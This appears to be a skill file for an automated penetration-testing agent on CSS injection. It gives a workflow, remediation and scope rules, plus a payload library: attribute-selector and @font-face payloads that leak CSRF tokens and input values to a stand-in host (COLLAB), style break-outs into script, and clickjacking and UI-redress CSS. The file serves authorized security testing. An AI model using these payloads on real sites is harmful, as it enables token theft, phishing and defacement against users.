---
skill: css-injection
name: CSS Injection Testing
version: 1.0.0
category: injection
severity: medium
owasp: [A03:2021]
cwe: [CWE-79, CWE-83]
tags: [vapt, injection, css, client-side, exfil]
inputs: [target, endpoints, parameter]
outputs: [findings.json, poc/, evidence/]
---

# CSS Injection

## Purpose
Detect injection of CSS into a response or stylesheet — enabling data
exfiltration via attribute selectors, content spoofing, UI redress,
clickjacking, and sometimes XSS via legacy browser quirks.

## When to Use
- Parameters reflected inside `<style>` blocks or `style="..."` attributes.
- Custom CSS fields ("theme", "custom styles", "branding").
- User-controlled class names rendered in HTML.
- Endpoints returning `text/css`.
- Email templates with user-controlled CSS.
- SVG files with embedded styles.

## Preconditions & Signals
- Input appears inside `<style>` or `style` attribute.
- Response `Content-Type: text/css` or `text/html`.
- Custom CSS features (themes, branding, custom styling).
- User-controlled HTML attributes (class, id, style).

## Agent Workflow
1. **Identify CSS sinks** — `style="..."`, `<style>`, external CSS
   controlled by user, `class`/`id` attributes, SVG styles.
2. **Baseline** — send unique marker, locate in CSS context.
3. **Break-out probe** — inject `}` or `</style>` to escape context.
4. **CSS exfil probe** — use attribute selectors to exfiltrate:
   - CSRF tokens from `<input value="...">`
   - Hidden form values
   - Link hrefs
   - Input values char-by-char
5. **Content spoofing** — inject `body{background:url(https://COLLAB/bg)}`
   or overlay forms.
6. **Clickjacking** — inject CSS that makes a victim click an invisible
   button (UI redress).
7. **Legacy XSS** — test `expression()` (IE), `url(javascript:...)`
   (old browsers), `@import` with data URIs.
8. **Evidence** — request/response, rendered CSS, exfil callback log,
   screenshot.

## Payload Library

**Basic CSS break-out**
```
}
</style>
</style><script>alert(1)</script>
```

**Content spoofing / defacement**
```css
body{background:url(https://COLLAB/bg)}
h1{display:none}
body{font-size:0}
```

**Clickjacking overlay**
```css
.overlay{position:fixed;top:0;left:0;width:100%;height:100%;opacity:0;z-index:9999}
```

**CSS exfil — attribute selector (char-by-char)**
```css
input[name="csrf"][value^="a"]{background:url(https://COLLAB/a)}
input[name="csrf"][value^="b"]{background:url(https://COLLAB/b)}
input[name="csrf"][value^="c"]{background:url(https://COLLAB/c)}
```

**CSS exfil — full value via :has() (modern browsers)**
```css
input[name="csrf"]:has([value^="a"]){background:url(https://COLLAB/a)}
```

**CSS exfil — link href**
```css
a[href^="https://target/admin"]{background:url(https://COLLAB/admin)}
a[href*="token"]{background:url(https://COLLAB/token)}
```

**CSS exfil — input value via :placeholder-shown**
```css
input[name="email"]:not(:placeholder-shown){background:url(https://COLLAB/filled)}
```

**CSS exfil — hidden form fields via @font-face + unicode-range**
```css
@font-face{font-family:x;src:url(https://COLLAB/font);unicode-range:U+41}
@font-face{font-family:y;src:url(https://COLLAB/font2);unicode-range:U+42}
input[value]{font-family:x,y}
```

**CSS exfil — scroll-to-text (advanced)**
```css
::selection{background:url(https://COLLAB/selection)}
```

**Legacy IE expression (historical)**
```css
width:expression(alert(1))
```

**@import bypass**
```css
@import url(https://COLLAB/evil.css);
@import "https://COLLAB/evil.css";
```

**SVG style injection**
```html
<svg><style>@import url(https://COLLAB/evil.css);</style></svg>
```

**Style attribute break-out**
```
";background:url(https://COLLAB/x);"
';background:url(https://COLLAB/x);'
```

**CSS custom property injection**
```css
--x: url(https://COLLAB/x);
background: var(--x);
```

**UI redress — hide legitimate button, show fake**
```css
.real-submit{display:none}
.fake-submit{display:block;position:absolute;top:0;left:0}
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Injected CSS applies to page | CSS injection confirmed |
| OOB callback from attribute selector | Exfil confirmed |
| Spoofed content renders | Content spoofing confirmed |
| Clickjacking overlay works | UI redress confirmed |
| `</style><script>` executes | Escalate to XSS |
| CSS encoded/stripped | Not CSS injection |

## False Positives
- CSS encoded (`&lt;`, `&gt;`, `&quot;`).
- CSS sanitizer strips dangerous properties.
- CSP `style-src 'self'` blocks inline/imported CSS.
- Payload rendered in a sandboxed iframe.

## Tooling
`Burp Suite` (Repeater), `Playwright`/`Puppeteer` (render validation),
`interactsh-client` (exfil callbacks), `css-exfil` research tools,
`nuclei -t css`.

## Reporting
Endpoint, parameter, CSS context, payload, exfil callback log,
spoofing/clickjacking screenshot, impact (data exfil, phishing,
defacement), CVSS.

## Remediation
- Context-aware CSS encoding (escape `{}`, `<>`, `;`, `:`).
- Allowlist CSS properties and values.
- CSP with `style-src 'self'` and nonces; disallow `unsafe-inline`.
- Do not allow user-controlled `<style>` or `style` attributes.
- Sanitise SVG styles.
- Avoid user-controlled class names in sensitive contexts.

## Safety & Rules
- Authorized scope only.
- Use a canary token in exfil URLs; never exfiltrate real CSRF tokens
  or PII.
- Do not spoof content for real users.
- Do not use CSS exfil against production users.
- Clean up injected CSS after testing.
- Log every payload.

## References
- OWASP: "CSS Injection"
- CWE-79 / CWE-83
- PortSwigger: "CSS injection"
- Heiderich et al.: "CSS Exfiltration" research